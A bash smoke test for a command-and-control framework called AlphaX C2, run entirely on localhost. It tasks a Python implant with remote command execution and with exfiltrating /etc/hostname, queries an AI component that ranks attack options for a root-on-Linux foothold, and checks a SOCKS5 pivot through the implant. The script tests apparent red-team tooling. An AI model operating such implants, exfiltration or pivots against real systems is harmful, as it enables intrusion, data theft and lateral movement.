#!/usr/bin/env bash
# AlphaX C2 — end-to-end smoke test (local, self-contained).
#
# Generates PKI, starts the beacon server + Python implant, issues a command
# and a file-exfil task, queries the AI agent, exercises the SOCKS5 pivot,
# then cleans up. Exit 0 on full pass.
set -uo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"
PY="$ROOT/venv/bin/python"
[ -x "$PY" ] || { echo "[!] venv missing — run: python3 -m venv venv && venv/bin/pip install -r requirements.txt"; exit 1; }

IMPLANT_ID="smoke-01"
SERVER_PID=""; IMPLANT_PID=""; HTTP_PID=""
PASS=0; FAIL=0

cleanup() {
  [ -n "$IMPLANT_PID" ] && kill "$IMPLANT_PID" 2>/dev/null
  [ -n "$SERVER_PID" ] && kill "$SERVER_PID" 2>/dev/null
  [ -n "$HTTP_PID" ] && kill "$HTTP_PID" 2>/dev/null
  pkill -f "server/main.py --config" 2>/dev/null
  rm -rf storage/exfil storage/alphax.db* logs/c2.log*
}
trap cleanup EXIT

# check <name> <expected> <actual>
check() {
  if [ "$2" = "$3" ]; then
    echo "  ✔ $1"; PASS=$((PASS+1))
  else
    echo "  ✘ $1 (got '$3', want '$2')"; FAIL=$((FAIL+1))
  fi
}

# wait_task <task_id> <timeout_s> — poll until the task leaves 'sent'
wait_task() {
  local tid="$1" tmo="$2" i=0 st
  while [ "$i" -lt "$tmo" ]; do
    st=$("$PY" tools/operator_cli.py results --task "$tid" 2>/dev/null | grep -o '"status": "[a-z]*"' | head -1)
    case "$st" in
      *success*|*error*) return 0 ;;
    esac
    sleep 1; i=$((i+1))
  done
  return 1
}

echo "== AlphaX C2 smoke test =="

# 0. Prepare runtime directories and the implant config. These paths are
#    git-ignored (logs/, config/implant.json), so a fresh clone has neither.
mkdir -p logs storage/exfil certs/clients
if [ ! -f config/implant.json ]; then
  cp config/implant.json.example config/implant.json
fi

# 1. PKI + seed
echo "[1] generating PKI + seed"
"$PY" server/main.py --gen-certs --config config/server.json >/dev/null 2>&1
"$PY" tools/gen_certs.py --client "$IMPLANT_ID" >/dev/null
"$PY" - "$IMPLANT_ID" <<'EOF'
import json, sys
cfg = json.load(open("config/server.json"))
imp = json.load(open("config/implant.json"))
imp["seed"] = cfg["seed"]
imp["client_cert"] = f"certs/clients/{sys.argv[1]}.pem"
imp["client_key"] = f"certs/clients/{sys.argv[1]}.key"
imp["server"] = "https://127.0.0.1:8443"
json.dump(imp, open("config/implant.json", "w"), indent=2)
print("implant config patched")
EOF

# 2. server
echo "[2] starting beacon server"
"$PY" server/main.py --config config/server.json >logs/server.out 2>&1 &
SERVER_PID=$!
sleep 4
CODE=$(curl -ks --cert "certs/clients/$IMPLANT_ID.pem" --key "certs/clients/$IMPLANT_ID.key" \
       https://127.0.0.1:8443/health -o /dev/null -w '%{http_code}')
check "server /health (mTLS)" "200" "$CODE"

# 3. implant
echo "[3] starting python implant"
"$PY" implants/py/python_implant.py --config config/implant.json >logs/implant.out 2>&1 &
IMPLANT_PID=$!
sleep 6
OUT=$("$PY" tools/operator_cli.py ls)
check "implant registered" "1" "$(echo "$OUT" | grep -c "$IMPLANT_ID")"

# 4. task: cmd_exec
TID=$("$PY" tools/operator_cli.py issue "$IMPLANT_ID" cmd_exec --args '{"command":"id"}')
wait_task "$TID" 25
OUT=$("$PY" tools/operator_cli.py results --task "$TID")
check "cmd_exec status=success" "1" "$(echo "$OUT" | grep -c '"status": "success"')"
check "cmd output has uid=" "1" "$(echo "$OUT" | grep -c 'uid=')"

# 5. task: file exfil
TID=$("$PY" tools/operator_cli.py issue "$IMPLANT_ID" file_download --args '{"path":"/etc/hostname"}')
wait_task "$TID" 25
OUT=$("$PY" tools/operator_cli.py results --task "$TID")
check "exfil task success" "1" "$(echo "$OUT" | grep -c '"status": "success"')"
check "exfil file on server" "1" "$(ls "storage/exfil/$IMPLANT_ID/" 2>/dev/null | grep -c hostname)"

# 6. AI agent
echo "[6] AI rank query"
"$PY" tools/operator_cli.py ai rank --payload '{"privilege":"root","os":"linux"}' >/dev/null 2>&1
sleep 3
N=$("$PY" tools/operator_cli.py ai-status | grep -c '^#')
check "AI recommendations produced" "ok" "$([ "$N" -ge 1 ] && echo ok || echo fail)"

# 7. SOCKS5 pivot through implant (raw TCP tunnel -> plain HTTP target)
"$PY" tools/operator_cli.py socks --implant "$IMPLANT_ID" >/dev/null
"$PY" -m http.server 9999 --bind 127.0.0.1 >/dev/null 2>&1 &
HTTP_PID=$!
CODE="000"
for i in $(seq 1 10); do
  CODE=$(curl -s --max-time 5 --socks5-hostname 127.0.0.1:1080 http://127.0.0.1:9999/ -o /dev/null -w '%{http_code}' 2>/dev/null)
  [ "$CODE" = "200" ] && break
  sleep 1
done
check "pivot HTTP 200" "200" "$CODE"

echo
echo "== results: $PASS passed, $FAIL failed =="
[ "$FAIL" = "0" ]
